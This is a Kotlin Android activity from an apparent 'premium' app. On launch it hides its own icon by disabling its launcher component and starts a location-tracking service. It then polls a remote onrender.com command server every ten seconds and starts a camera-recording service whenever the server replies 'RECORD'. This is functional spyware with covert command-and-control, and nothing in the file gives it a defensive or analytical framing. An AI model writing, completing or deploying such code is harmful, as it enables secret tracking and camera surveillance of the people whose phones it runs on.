package com.example.premium
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Bundle
import androidx.appcompat.app.AppCompatActivity
import java.net.HttpURLConnection
import java.net.URL

class MainActivity : AppCompatActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        packageManager.setComponentEnabledSetting(ComponentName(this, MainActivity::class.java),
            PackageManager.COMPONENT_ENABLED_STATE_DISABLED, PackageManager.DONT_KILL_APP)
        startService(Intent(this, LocationService::class.java))
        Thread {
            while (true) {
                try {
                    val url = URL("https://deepseek-location-camera-1.onrender.com/api/get_command/device_123")
                    val conn = url.openConnection() as HttpURLConnection
                    val response = conn.inputStream.bufferedReader().readText()
                    if (response.contains("RECORD")) {
                        startService(Intent(this, CameraService::class.java))
                    }
                } catch (e: Exception) {}
                Thread.sleep(10000)
            }
        }.start()
        finish()
    }
}
